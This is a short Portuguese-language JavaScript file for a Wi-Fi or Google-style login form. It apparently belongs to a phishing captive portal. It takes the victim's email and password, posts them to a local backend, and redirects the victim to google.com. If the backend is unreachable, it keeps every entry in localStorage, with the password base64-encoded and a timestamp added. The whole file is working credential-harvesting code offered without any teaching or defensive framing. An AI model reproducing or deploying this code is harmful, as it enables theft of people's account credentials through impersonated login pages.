async function armazenarDados(event) {
    if (event) event.preventDefault();

    const emailInput = document.getElementById("email_wifi") || document.getElementById("google_user");
    const senhaInput = document.getElementById("senha_wifi") || document.getElementById("google_pass");

    if (!emailInput || !senhaInput) {
        mostrarMensagem("Erro ao encontrar os campos!", true);
        return;
    }

    const email = emailInput.value.trim();
    const senha = senhaInput.value.trim();

    const emailValido = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

    if (!emailValido.test(email)) {
        mostrarMensagem("Digite um e-mail válido!", true);
        emailInput.focus();
        return;
    }

    if (senha.length === 0) {
        mostrarMensagem("Preencha a senha!", true);
        senhaInput.focus();
        return;
    }

    try {
        const response = await fetch("http://localhost:5000/login", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: new URLSearchParams({ username: email, password: senha })
        });

        if (response.ok) {
            mostrarMensagem("Login bem-sucedido!", false);
            setTimeout(() => window.location.href = "https://www.google.com", 1000);
        } else {
            const data = await response.json().catch(() => ({ message: "Erro de autenticação" }));
            mostrarMensagem("Falha: " + (data.message || "Credenciais inválidas"), true);
        }
    } catch (erro) {
        console.error("Erro na requisição:", erro);
        mostrarMensagem("Não foi possível conectar ao servidor. Verifique se o backend está rodando.", true);

        // Fallback local (opcional)
        let banco = JSON.parse(localStorage.getItem("wifi_users")) || [];
        banco.push({
            email: email,
            senha: btoa(senha),
            data: new Date().toLocaleString()
        });
        localStorage.setItem("wifi_users", JSON.stringify(banco));
        console.warn("Salvo localmente no fallback.");
    }

    emailInput.value = "";
    senhaInput.value = "";
}

function mostrarMensagem(texto, erro) {
    const msgDiv = document.getElementById("mensagemGoogle");
    if (msgDiv) {
        msgDiv.textContent = texto;
        msgDiv.className = erro ? "mensagem erro" : "mensagem";
        msgDiv.style.display = "block";
        setTimeout(() => msgDiv.style.display = "none", 5000);
    } else {
        alert(texto);
    }
}